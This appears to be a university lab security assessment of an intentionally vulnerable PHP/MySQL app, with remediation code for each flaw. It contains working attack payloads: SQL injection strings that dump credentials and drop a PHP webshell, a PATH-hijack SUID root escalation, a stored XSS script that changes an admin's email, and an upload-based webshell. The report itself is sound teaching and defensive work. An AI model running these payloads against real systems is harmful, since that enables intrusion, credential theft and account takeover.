# Security Assessment Report — VulnShop Lab

**Scope:** a purpose-built, intentionally vulnerable PHP/MySQL application
(`docker-compose` lab) demonstrating three independent attack chains.
**Environment:** `php:8.2-apache` + `mysql:8.0`, app at `http://localhost:8088`.
**Audience:** university cybersecurity coursework.

> Every proof-of-concept in this report was executed against the running lab;
> the quoted outputs are real. The application is insecure **by design** — do
> not deploy it anywhere reachable by others.

## Summary

| # | Chain | Entry vulnerability | Worst outcome |
|---|-------|--------------------|---------------|
| 1 | SQLi → Webshell → Root | SQL injection (`CWE-89`) | Full DB disclosure + **root** on the host |
| 2 | Stored XSS → CSRF | Stored XSS (`CWE-79`) + missing CSRF token (`CWE-352`) | Admin account takeover |
| 3 | Upload → RCE → Root | Unrestricted file upload (`CWE-434`) | RCE + **root** on the host |

A common **local privilege-escalation** flaw (`CWE-250`/`CWE-426`, a SUID
binary with an unsanitised `PATH`) turns every web-level compromise into root.

---

## Attack 1 — SQL Injection → Webshell → Privilege Escalation

### Vulnerability
`app/vuln-sqli/login.php` and `app/vuln-sqli/search.php` build SQL by string
concatenation of untrusted input:

```php
// login.php — username concatenated directly
$query = "SELECT id, username, role FROM users WHERE username='$u' AND password='$p'";

// search.php — search term concatenated directly
$query = "SELECT id, name, price FROM products WHERE name LIKE '%$q%'";
```

Compounding issues:
- The application DB account (`appuser`) was granted the **global `FILE`
  privilege**, and `secure_file_priv` points at a directory **mounted under
  the web docroot** — enabling `SELECT ... INTO OUTFILE` to write an
  executable webshell.
- Passwords are stored as **unsalted MD5**.
- SQL errors are echoed to the page.

### Impact
- **Authentication bypass** (log in as any user without a password).
- **Full database disclosure** via UNION injection (all usernames + hashes).
- **Remote code execution** as `www-data` by writing a PHP webshell to disk.
- **Root** on the container by chaining the webshell into the SUID privesc.

### Proof of Concept
```text
# 1. Auth bypass — Username field:
admin'-- -
   => "Login OK — welcome admin (role: admin)"

# 2. Writable dir:
zzz' UNION SELECT 1,@@secure_file_priv,3-- -
   => /var/www/html/vuln-sqli/dump/

# 3. Credential dump:
zzz' UNION SELECT id,CONCAT(username,0x3a,password),role FROM users-- -
   => admin:095dc5fefafb9cf5dec57ac7073b4cf7   (MD5 "S3cureAdmin!")
   => alice:482c811da5d5b4bc6d497ffa98491e38   (MD5 "password123")

# 4. Webshell drop:
zzz' UNION SELECT '<?php system($_GET[0]); ?>','','' INTO OUTFILE '/var/www/html/vuln-sqli/dump/shell.php'-- -

# 5. RCE:  GET /vuln-sqli/dump/shell.php?0=id   =>  uid=33(www-data) ...

# 6. Root (through the webshell):
cd /tmp && printf '#!/bin/sh\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n' > tar \
  && chmod +x tar && PATH=/tmp:$PATH /usr/local/bin/backup-helper && /tmp/rootbash -p -c id
   => uid=33(www-data) ... euid=0(root)
```

### Remediation

**1. Use prepared statements / parameterised queries — never concatenate.**

```php
// login.php (fixed)
$stmt = $mysqli->prepare(
    'SELECT id, username, role, password FROM users WHERE username = ?'
);
$stmt->bind_param('s', $_POST['username']);
$stmt->execute();
$row = $stmt->get_result()->fetch_assoc();

// Verify against a strong, salted hash (see #2), constant-time by design:
if ($row && password_verify($_POST['password'], $row['password'])) {
    session_regenerate_id(true);
    $_SESSION['user_id'] = $row['id'];
    $_SESSION['role']    = $row['role'];
} else {
    $error = 'Invalid credentials.';   // generic; no SQL errors leaked
}
```

```php
// search.php (fixed) — bind the LIKE term, escape wildcards
$term = '%' . addcslashes($_GET['q'] ?? '', '%_\\') . '%';
$stmt = $mysqli->prepare('SELECT id, name, price FROM products WHERE name LIKE ?');
$stmt->bind_param('s', $term);
$stmt->execute();
$res = $stmt->get_result();
```

**2. Store passwords with a slow, salted hash.**

```php
// at registration / password change
$hash = password_hash($plaintext, PASSWORD_DEFAULT);   // bcrypt/argon2, per-user salt
// login verification: password_verify($plaintext, $hash)
```

**3. Least privilege for the DB account — remove `FILE`, restrict file I/O.**

```sql
REVOKE FILE ON *.* FROM 'appuser'@'%';
GRANT SELECT, INSERT, UPDATE, DELETE ON appdb.* TO 'appuser'@'%';
```
```ini
# my.cnf — forbid file writes entirely
secure_file_priv = NULL
```
Never mount a DB-writable directory inside the web docroot.

**4. Don't leak errors in production.**

```ini
display_errors = Off
log_errors = On
```

**5. Fix the privilege-escalation vector (shared by Attacks 1 & 3):**

- Remove the SUID bit, or if a privileged helper is truly required, call
  external programs by **absolute path**, scrub the environment, and drop
  privileges:

```c
/* backup-helper (fixed) */
#include <stdlib.h>
#include <unistd.h>
int main(void) {
    /* no setuid(0); run as the invoking user */
    char *env[] = { "PATH=/usr/bin:/bin", NULL };
    execle("/bin/tar", "tar", "-czf", "/var/backups/webroot.tar.gz",
           "-C", "/var/www", "html", (char*)NULL, env);   /* absolute path, clean env */
    return 1;
}
```
```bash
chmod u-s /usr/local/bin/backup-helper      # drop SUID
```
- Run the web server as an unprivileged user and run the container with
  `no-new-privileges` and a read-only root filesystem:

```yaml
# docker-compose.yml (hardened web service)
web:
  security_opt: ["no-new-privileges:true"]
  read_only: true
  tmpfs: ["/tmp"]
  cap_drop: ["ALL"]
```

---

## Attack 2 — Stored XSS → CSRF (Account Takeover)

### Vulnerability
`app/vuln-xss-csrf/comment.php` stores the comment body and later renders it
**without output encoding and with no Content-Security-Policy**:

```php
echo $row['body'];     // raw HTML/JS sink -> stored XSS
```

`app/vuln-xss-csrf/change_email.php` performs a state change on `POST` using
only the ambient session, with **no anti-CSRF token**, no origin check, and no
`SameSite` restriction on the session cookie:

```php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // no token check at all
    $stmt = mysqli_prepare($mysqli, 'UPDATE users SET email=? WHERE id=?');
    ...
}
```

### Impact
Any visitor's comment runs JavaScript in every other viewer's session,
including the admin's. Chained with the tokenless email-change endpoint, an
attacker silently changes the **admin's** email — the first move in a full
account takeover (password-reset emails then flow to the attacker).

### Proof of Concept
Stored comment:
```html
<script>fetch("/vuln-xss-csrf/change_email.php",{method:"POST",
 headers:{"Content-Type":"application/x-www-form-urlencoded"},
 credentials:"include",body:"email=attacker@evil.test"});</script>
```
Verified in a real headless browser — the admin only logged in and opened the
comments page:
```text
POST .../change_email.php -> 200   body: email=browser-xss-csrf@evil.test
DB:  admin  admin@lab.local   ->   admin  browser-xss-csrf@evil.test
```

### Remediation

**1. Output-encode on render (stops the XSS).**

```php
// comment.php (fixed)
echo htmlspecialchars($row['body'], ENT_QUOTES | ENT_HTML5, 'UTF-8');
```

**2. Add a Content-Security-Policy as defence-in-depth** (blocks inline JS even
if an encoding is ever missed):

```php
// top of every page / in a front controller
header("Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'");
header('X-Content-Type-Options: nosniff');
```

**3. Require a per-session CSRF token on all state-changing requests.**

```php
// issue a token (once per session)
if (empty($_SESSION['csrf'])) {
    $_SESSION['csrf'] = bin2hex(random_bytes(32));
}

// in the form
echo '<input type="hidden" name="csrf" value="'
   . htmlspecialchars($_SESSION['csrf'], ENT_QUOTES) . '">';

// change_email.php (fixed) — verify before acting
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!hash_equals($_SESSION['csrf'] ?? '', $_POST['csrf'] ?? '')) {
        http_response_code(403);
        exit('CSRF validation failed');
    }
    $stmt = $mysqli->prepare('UPDATE users SET email=? WHERE id=?');
    $stmt->bind_param('si', $_POST['email'], $_SESSION['user_id']);
    $stmt->execute();
}
```

**4. Harden the session cookie** (so cross-site requests can't carry it and
script can't read it):

```php
session_set_cookie_params([
    'httponly' => true,     // JS cannot read the cookie
    'samesite' => 'Strict', // not sent on cross-site requests
    'secure'   => true,     // HTTPS only
]);
session_start();
```

> Note: XSS and CSRF must **both** be fixed. A CSRF token alone is useless if an
> attacker has XSS, because injected script running in the page can simply read
> the token. Encoding output + CSP removes that capability; the token then
> stops classic cross-origin CSRF.

---

## Attack 3 — Unrestricted File Upload → RCE → Root

### Vulnerability
`app/vuln-upload/upload.php` trusts the client filename and performs **no
validation** before saving into a PHP-executing directory:

```php
$name = basename($_FILES['file']['name']);     // only strips path
$dest = $UP_DIR . '/' . $name;                 // ./uploads/<name>
move_uploaded_file($_FILES['file']['tmp_name'], $dest);   // no checks at all
```

No extension allow-list, no MIME/content inspection, no re-encoding, and the
`uploads/` directory is under the docroot with PHP execution enabled.

### Impact
Any visitor uploads `evil.php` and requests it, gaining **remote code
execution** as `www-data`, then **root** via the shared SUID privesc.

### Proof of Concept
```php
<?php system($_GET["cmd"]); ?>
```
```text
POST /vuln-upload/upload.php  (file=evil.php)        => Uploaded: evil.php
GET  /vuln-upload/uploads/evil.php?cmd=id            => uid=33(www-data) ...
... PATH-hijack backup-helper through the shell      => euid=0(root)
GET  .../evil.php?cmd=cat /root/flag.txt             => FLAG{root_access_achieved_in_lab}
```

### Remediation

**1. Validate by content, not by the client-supplied name; use an allow-list;
re-generate the stored name and extension.**

```php
// upload.php (fixed)
$allowed = [
    'image/jpeg' => 'jpg',
    'image/png'  => 'png',
    'application/pdf' => 'pdf',
];

$tmp  = $_FILES['file']['tmp_name'];
$mime = (new finfo(FILEINFO_MIME_TYPE))->file($tmp);   // detect real type
if (!isset($allowed[$mime])) {
    http_response_code(415);
    exit('File type not allowed.');
}

// For images, re-encode to strip any embedded payload (defang polyglots):
if (str_starts_with($mime, 'image/')) {
    $img = imagecreatefromstring(file_get_contents($tmp));
    if ($img === false) { http_response_code(422); exit('Invalid image.'); }
}

// Never reuse the client name/extension:
$ext      = $allowed[$mime];
$safeName = bin2hex(random_bytes(16)) . '.' . $ext;
$dest     = $UP_DIR . '/' . $safeName;

if (str_starts_with($mime, 'image/')) {
    imagejpeg($img, $dest);                    // re-encoded, not the raw upload
} else {
    move_uploaded_file($tmp, $dest);
}
```

**2. Make the upload directory non-executable** (defence-in-depth — even a
`.php` that lands there cannot run):

```apache
# app/vuln-upload/uploads/.htaccess
php_admin_flag engine off
SetHandler none
RemoveHandler .php .phtml .php3 .php4 .php5 .phar
RemoveType .php .phtml
Require all granted
```
Better still, store uploads **outside the docroot** and serve them through a
script that sets `Content-Disposition: attachment` and a fixed `Content-Type`.

**3. Enforce size limits and reject double extensions / null bytes** (the
allow-list + random name above already neutralises `shell.php.jpg`,
`shell.pHp`, `shell.php%00.jpg`, etc.).

**4. Apply the same privilege-escalation fix as Attack 1** (drop the SUID bit,
`no-new-privileges`, least-privilege container) so an upload-based RCE cannot
reach root.

---

## Consolidated remediation checklist

- [ ] Parameterised queries everywhere; no string-built SQL.
- [ ] `password_hash()` / `password_verify()` (bcrypt/argon2), never MD5.
- [ ] DB account: drop `FILE`; `secure_file_priv = NULL`; grant only CRUD on `appdb`.
- [ ] `display_errors = Off`, log server-side only.
- [ ] Output-encode all user data (`htmlspecialchars`) + strict CSP + `nosniff`.
- [ ] Per-session CSRF tokens (`hash_equals`) on every state change.
- [ ] Session cookie `HttpOnly`, `SameSite=Strict`, `Secure`.
- [ ] Uploads: content-type allow-list, re-encode, random name, non-executable
      dir (ideally outside docroot), size limits.
- [ ] No SUID binaries calling programs via `$PATH`; absolute paths + clean env.
- [ ] Container hardening: `no-new-privileges`, `cap_drop: ALL`, read-only FS,
      unprivileged runtime user.
